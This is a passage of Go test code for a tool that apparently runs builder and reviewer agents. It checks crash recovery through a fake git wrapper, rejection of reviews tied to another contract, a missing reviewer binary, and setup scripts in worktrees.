	}
	bin := t.TempDir()
	write(t, filepath.Join(bin, "git"), "#!/bin/sh\n"+shell(real)+" \"$@\"\ncode=$?\ncase \"$*\" in *\"update-ref --no-deref "+goalBranch+" \"*) kill -9 $PPID ;; esac\nexit $code\n")
	if err := os.Chmod(filepath.Join(bin, "git"), 0o755); err != nil {
		t.Fatal(err)
	}
	cmd := draoi(t, root, "run", "g")
	cmd.Env = append(os.Environ(), "PATH="+bin+string(os.PathListSeparator)+os.Getenv("PATH"))
	out, err := cmd.CombinedOutput()
	if err == nil || cmd.ProcessState.Exited() || tip(t, root) == base || state(t, root).Status != store.Verifying {
		t.Fatalf("%v, state %+v\n%s", err, state(t, root), out)
	}
	if _, err := os.Stat(attemptFile(root, 1, "evidence.json")); err != nil {
		t.Errorf("the reviewer deleted it, and it was not saved again before the move: %v", err)
	}
	wantRun(t, root, Accepted, 0, 0, 0)
}

func TestReview_OfAnotherContractDoesNotCount(t *testing.T) {
	t.Parallel()
	for _, status := range []store.Status{store.Accepted, store.Verifying} {
		t.Run(string(status), func(t *testing.T) {
			t.Parallel()
			root := approvedReview(t, goal{}, list(good), nil, list(finds(t)))
			wantRun(t, root, Accepted, 1, 0, 1)
			rs := reviews(t, root)
			rs.List[0].ContractHash = "another"
			saveReviews(t, root, rs)
			setState(t, root, func(st *store.TaskState) { st.Status = status })
			wantExit(t, draoi(t, root, "run", "g"), 2, "no review on record")
		})
	}
}

// Not parallel, because it changes the environment.
func TestReview_ReviewerMustBeInstalledBeforeABuilderIsPaid(t *testing.T) {
	bin := t.TempDir()
	t.Setenv("PATH", bin+string(os.PathListSeparator)+os.Getenv("PATH"))
	tool := filepath.Join(bin, "my-reviewer")
	if err := os.Symlink("/bin/sh", tool); err != nil {
		t.Fatal(err)
	}
	root := reviewed(t, goal{}, list(good), nil, nil)
	write(t, filepath.Join(root, ".draoi/config.json"), `{"agents":{"first":{"use":"fake","fake_script":[`+quote(good)+`]},"rev":{"command":["my-reviewer"]}},"roles":{"build":"first","review":"rev"}}`)
	mustApprove(t, root)
	if err := os.Remove(tool); err != nil {
		t.Fatal(err)
	}
	wantExit(t, draoi(t, root, "run", "g"), 3, `agent rev: "my-reviewer" was not found`)
	if st := state(t, root); st.Attempt != 0 {
		t.Errorf("a builder was started: %+v", st)
	}
}

func TestReview_Setup(t *testing.T) {
	t.Parallel()
	t.Run("runs in its worktree", func(t *testing.T) {
		t.Parallel()
		seen := filepath.Join(t.TempDir(), "seen")
		root := reviewed(t, goal{}, list(good), nil, list("grep -qxF \"$(pwd -P)\" "+seen+" && "+finds(t)))
		setSetup(t, root, "pwd -P >> "+seen)
		mustApprove(t, root)
		wantRun(t, root, Accepted, 1, 0, 1)
	})
	t.Run("changes settings", func(t *testing.T) {
		t.Parallel()
		flag := filepath.Join(t.TempDir(), "flag")
		// The goal check is the last thing before the review.
		root := reviewed(t, goal{goalCheck: "touch " + flag}, list(good), nil, list(finds(t)))
		setSetup(t, root, "if test -e "+flag+"; then git config core.autocrlf true; fi")
		mustApprove(t, root)
		outcome, calls, _, err := runCrew(t, context.Background(), root)
		wantError(t, err, "git settings changed")
		if outcome != "" || calls["rev"] != 0 {
			t.Errorf("outcome %q, calls %v", outcome, calls)
		}
	})
}
